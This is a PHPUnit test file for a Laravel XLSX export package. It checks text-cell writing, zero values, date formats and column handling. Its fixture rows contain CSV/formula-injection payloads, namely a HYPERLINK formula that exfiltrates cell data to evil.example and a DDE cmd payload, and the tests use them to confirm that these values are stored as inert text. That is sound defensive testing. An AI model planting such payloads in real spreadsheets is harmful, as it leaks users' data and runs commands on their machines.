<?php

namespace audunru\ExportResponse\Tests\Unit;

use audunru\ExportResponse\Tests\TestCase;
use DateTimeImmutable;
use Illuminate\Support\Facades\File;
use Illuminate\Support\LazyCollection;
use Illuminate\Testing\TestResponse;
use ZipArchive;

class CollectionToXlsxTest extends TestCase
{
    private const ROWS = [
        ['id' => 1, 'name' => '=HYPERLINK("https://evil.example/?x="&A1,"Click")', '=key' => 'Navn', 'amount' => -5, 'meta' => null],
        ['id' => 2, 'name' => "+cmd|' /C calc'!A0", '=key' => '=1+1', 'amount' => 10, 'meta' => null],
    ];

    public function test_it_writes_strings_as_text_cells()
    {
        $response = new TestResponse(collect(self::ROWS)->toXlsx('filename.xlsx'));

        $this->assertXlsxHasNoFormulasAndKeepsValues($response->streamedContent());
    }

    public function test_it_writes_strings_as_text_cells_from_lazy_collection()
    {
        $response = new TestResponse(LazyCollection::make(self::ROWS)->toXlsx('filename.xlsx'));

        $this->assertXlsxHasNoFormulasAndKeepsValues($response->streamedContent());
    }

    public function test_it_keeps_zero_values()
    {
        $response = new TestResponse(collect([['int' => 0, 'float' => 0.0, 'string' => '0', 'false' => false]])->toXlsx('filename.xlsx'));

        $sheet = $this->getXlsxPart($response->streamedContent(), 'xl/worksheets/sheet1.xml');

        $this->assertMatchesRegularExpression('~<c r="A2"[^>]*><v>0</v></c>~', $sheet);
        $this->assertMatchesRegularExpression('~<c r="B2"[^>]*><v>0</v></c>~', $sheet);
        $this->assertMatchesRegularExpression('~<c r="C2"[^>]*><is><t>0</t></is></c>~', $sheet);
        $this->assertStringNotContainsString('r="D2"', $sheet);
    }

    public function test_it_writes_dates_with_a_date_format()
    {
        $response = new TestResponse(collect([
            ['date' => new DateTimeImmutable('2026-01-02'), 'datetime' => new DateTimeImmutable('2026-01-02 13:14:15')],
        ])->toXlsx('filename.xlsx'));
        $content = $response->streamedContent();

        $this->assertSame(['46024', 'yyyy-mm-dd'], $this->getValueAndFormat($content, 'A2'));
        $this->assertSame(['46024.5515625', 'yyyy-mm-dd hh:mm:ss'], $this->getValueAndFormat($content, 'B2'));
    }

    public function test_it_writes_header_row_from_empty_collection_with_columns()
    {
        $response = new TestResponse(LazyCollection::make([])->toXlsx('filename.xlsx', columns: ['date', 'amount']));

        $this->assertSame([['date', 'amount']], $this->getRows($response->streamedContent()));
    }

    public function test_it_reads_lazy_collection_once_with_columns()
    {
        $reads = 0;
        $rows = LazyCollection::make(function () use (&$reads) {
            $reads++;
            yield ['id' => 1];
            yield ['id' => 2];
        });

        $response = new TestResponse($rows->toXlsx('filename.xlsx', columns: ['id']));

        $this->assertSame([['id'], [1], [2]], $this->getRows($response->streamedContent()));
        $this->assertSame(1, $reads);
    }

    public function test_it_writes_given_columns_in_order()
    {
        $response = new TestResponse(collect([
            ['id' => 1, 'name' => 'Navn', 'data' => ['foo' => 'bar']],
        ])->toXlsx('filename.xlsx', columns: ['data.foo', 'missing', 'id']));

        $this->assertSame([['data.foo', 'missing', 'id'], ['bar', '', 1]], $this->getRows($response->streamedContent()));
    }

    public function test_it_matches_column_name_that_contains_a_dot()
    {
        $response = new TestResponse(collect([
            ['id' => 1, 'Price inc. VAT' => 125],
        ])->toXlsx('filename.xlsx', columns: ['Price inc. VAT']));

        $this->assertSame([['Price inc. VAT'], [125]], $this->getRows($response->streamedContent()));
    }

    public function test_it_writes_repeated_column_once()
    {
        $response = new TestResponse(collect([
            ['id' => 1, 'name' => 'Navn', '2025' => 5],
        ])->toXlsx('filename.xlsx', columns: ['2025', 2025, 'id', 'name', 'id']));

        $this->assertSame([['2025', 'id', 'name'], [5, 1, 'Navn']], $this->getRows($response->streamedContent()));
    }

    private function getRows(string $content): array
    {
        return $this->getExcelReader($content)->noHeaderRow()->getRows()->toArray();
    }

    private function getValueAndFormat(string $content, string $reference): array
    {
        $sheet = simplexml_load_string($this->getXlsxPart($content, 'xl/worksheets/sheet1.xml'));
        $styles = simplexml_load_string($this->getXlsxPart($content, 'xl/styles.xml'));
        $sheet->registerXPathNamespace('x', 'http://schemas.openxmlformats.org/spreadsheetml/2006/main');
        $styles->registerXPathNamespace('x', 'http://schemas.openxmlformats.org/spreadsheetml/2006/main');

        $cell = $sheet->xpath("//x:c[@r='$reference']")[0];
        $formatId = (string) $styles->cellXfs->xf[(int) $cell['s']]['numFmtId'];
        $format = $styles->xpath("//x:numFmt[@numFmtId='$formatId']")[0] ?? null;

        return [(string) $cell->v, (string) ($format['formatCode'] ?? '')];
    }

    private function getXlsxPart(string $content, string $name): string
    {
        $filename = tempnam(sys_get_temp_dir(), '');
        File::put($filename, $content);
        $zip = new ZipArchive;
        $zip->open($filename);
        $part = $zip->getFromName($name);
        $zip->close();

        return $part;
    }

    private function assertXlsxHasNoFormulasAndKeepsValues(string $content): void
    {
        $sheet = $this->getXlsxPart($content, 'xl/worksheets/sheet1.xml');

        $this->assertStringNotContainsString('<f>', $sheet);

        // Read the XML, because the openspout reader also converts strings that start with "=" into formulas
        $xml = simplexml_load_string($sheet);
        $xml->registerXPathNamespace('x', 'http://schemas.openxmlformats.org/spreadsheetml/2006/main');
        $strings = array_map('strval', $xml->xpath("//x:c[@t='inlineStr']/x:is/x:t"));
        foreach (['=key', '=HYPERLINK("https://evil.example/?x="&A1,"Click")', "+cmd|' /C calc'!A0", '=1+1'] as $value) {
            $this->assertContains($value, $strings);
        }
        $this->assertStringContainsString('<v>-5</v>', $sheet);
    }
}
